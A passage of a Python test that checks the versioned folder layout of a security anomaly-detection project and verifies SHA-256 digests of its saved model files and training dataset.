    v2_dir = os.path.join(models_dir, "v2.0.0")

    assert not os.path.exists(os.path.join(models_dir, "active.json"))
    assert os.path.isdir(os.path.join(v2_dir, "phase3_baseline"))
    assert os.path.isdir(os.path.join(v2_dir, "phase4_archive"))
    assert os.path.exists(os.path.join(v2_dir, "phase4_archive", "threshold_evaluation_report.json"))

    expected_sha256 = {
        os.path.join(models_dir, "feature_scaler.joblib"): "0AAC275A37F6525F49E81DC98F3CFC877A131F171A9C423E9D99979E90474AC7",
        os.path.join(models_dir, "iso_forest.joblib"): "7D400CDB630205B8106804FABCD6B049F8E254C74DC402C03C3D8683F759B83A",
        os.path.join(models_dir, "rf_classifier.joblib"): "E5EB37CC1D16F93BCA636832A59605A2DF3D60983AE6EFC75B5C919863BD36A7",
        os.path.join(backend_dir, "datasets", "security_events_training.csv"): "4D4D97B380EDB03E1399F9866330E50AF811D32F564D1557E991DADE1B87644D",
    }
    for path, digest in expected_sha256.items():
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(65536), b""):
                h.update(chunk)
        assert h.hexdigest().upper() == digest



